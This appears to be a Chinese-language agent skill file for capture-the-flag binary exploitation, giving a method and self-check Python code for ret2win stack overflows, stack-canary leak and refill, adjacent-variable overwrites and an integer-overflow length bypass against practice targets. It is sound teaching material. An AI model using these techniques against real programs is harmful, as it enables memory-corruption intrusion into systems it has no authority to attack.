---
id: pwn-payload-byte-layout-selfcheck
name: 已知 win 地址的 pwn payload：先写字节布局表 + struct.pack 回读自检，再发送
description: 已知 win 地址时，先把栈/结构体布局写成显式字节表并用 struct.pack 回读自检，再发送；含整数溢出「低 8 位归零」、canary 两阶段回填、小端打包等易错点。
tags: [pwn, reverse, harvested]
stage: search
domain: [pwn, reverse]
phase: expert
source: harvested
imported_at: 2026-12-03
---

# 已知 win 地址的 pwn payload：先写字节布局表 + struct.pack 回读自检，再发送

## 触发信号
- 拿到一个 pwn 靶题（真实 ELF 或模拟进程都算），**题面/源码里已经给了 win 地址**（如 `WIN_ADDR = 0x401176`），但团队在「偏移是多少」「要不要加 ret」「canary 填哪」上反复试错。
- 执行记录里出现「先发 72 个 A 试试」「崩了再加 8 个 A」「canary 猜一个」这类**盲试**，而不是先算布局。
- 目标进程只回 `[process crashed] ...`，没有 gdb、没有 core、没有 ASLR 信息可看 —— 运行时反馈几乎为零，只能靠静态布局。

## 步骤
1. **把布局写成一张显式的字节表再动手**，每个字段标出 `[start:end)`：
   ```
   buf[0:32] | canary[32:40] | saved rbp[40:48] | ret[48:56]
   buf[0:64] | saved rbp[64:72] | ret[72:80]
   buf[0:32] | authorized[32:36]
   ```
   偏移 = 缓冲区大小 + 中间字段大小之和，**不要用「试到不崩为止」反推**。
2. **用 run_python 打印每个 payload 的长度与关键切片，并解包回读**，把「我以为写进去了」变成「字节确实在」：
   ```python
   import struct
   p64 = lambda x: struct.pack('<Q', x)
   WIN = 0x401176
   p = b'A'*72 + p64(WIN)
   assert len(p) == 80
   assert struct.unpack('<Q', p[72:80])[0] == WIN      # 回读校验
   print(len(p), p[72:80].hex())                        # 80 7611400000000000
   ```
   小端打包的肉眼特征：`0x401176` → `76 11 40 00 00 00 00 00`，**低字节在前**；写成 `00 00 00 00 40 11 76` 就是大端，必崩。
3. **canary 类必须两阶段**：阶段1 用 `%p` 让程序自己回显 canary（`canary = 0x...`），阶段2 把该值 `p64()` 原样回填到 `buf` 之后。**canary 的 LSB 通常是 `\x00`**，回填时不要「顺手去掉」或补成 8 字节以外的长度。
4. **相邻变量覆盖类只需「非零」**：`authorized` 是 4 字节 int 时，`b'\x01\x00\x00\x00'` 即可；off-by-one 只需 1 个字节 `b'\x01'`。别写满 8 字节把后面的字段也踩了。
5. **整数溢出类：让长度检查的低 8 位归零**。检查是 `len & 0xFF < 16` 时，`len=24` 仍得 24（不通过），必须凑 `len = 256`（`256 & 0xFF == 0`）：
   ```python
   p = b'A'*16 + b'\x01\x00\x00\x00' + b'B'*236
   assert len(p) == 256 and (len(p) & 0xFF) == 0 and p[16:20] != b'\x00'*4
   ```
6. **玩具 CPU / 受限指令集**：源码只认 `0x01 + <addr:8B LE>` 时，payload 就是 `b'\x01' + p64(win)`（9 字节），不要塞真实 shellcode。
7. **真 ELF 且 win 内有 glibc 调用**（`puts`/`printf`）时，才需要前置一个 `ret` gadget 做 16 字节对齐：`b'A'*72 + p64(ret) + p64(win)`。判据是 win 反汇编里有没有 `call puts@plt` 之类；纯 `execve` 的 win 不需要。
8. **发送前统一做上限检查**：`assert all(len(x) <= MAX_INPUT for x in payloads)`（本次工具 `MAX_INPUT = 4096`）。

## 证据
- 本次 run_python 自检输出（全部通过断言）：
  - `overflow_auth 36 4141...4101000000`（32 个 A + `01 00 00 00`）
  - `off_by_one 17 4141...4101`（16 个 A + `01`）
  - `len24 &0xFF = 24`（**不通过**）→ `len256 &0xFF = 0, len>=20 True, data[16:20] 01000000`（通过）
  - `ret2win 80 7611400000000000 -> 0x401176`（回读等于 win）
  - `canary 56 0000fecaefbeadde 7611400000000000`（canary 在 `[32:40]`、ret 在 `[48:56]`）
  - `shellcode 9 017611400000000000`
- 反证：`len=24` 的整数溢出 payload 在 `& 0xFF` 后仍是 24，检查条件 `< 16` 不成立 —— 这就是「长度变小」与「低 8 位归零」两种直觉的分界点。

## 坑
- **别用「试到不崩」定偏移**：模拟进程只回 `[process crashed]`，没有 core 可看，试错等于盲猜；先写字节表再算。
- **整数溢出不是「长度变小」而是「低 8 位归零」**：`24 & 0xFF = 24` 不绕过，`256 & 0xFF = 0` 才绕过；用 256 的倍数最省字节。
- **小端打包别写反**：`struct.pack('<Q', 0x401176)` 是 `76 11 40 00 ...`；手写 hex 时最容易把高位放前面。
- **canary 回填要逐字节原样**：从 `%p` 拿到的是整数，`p64()` 后 8 字节；LSB 为 `\x00` 是正常的，不要截断。
- **相邻变量只需非零**：写 `b'\x01'` 就够，写满 8 字节可能踩到后面的字段导致别的判定失败。
- **`%s` 在模拟内存模型里常返回 `(nil)`**：只有 `%N$p` 能取栈上 qword；别在 `%s` 上耗预算。
- **发送用 hex 模式**：`send_input(hex=p.hex())`，别把 `b'\x01'` 塞进 text 模式（会被当字面反斜杠）。
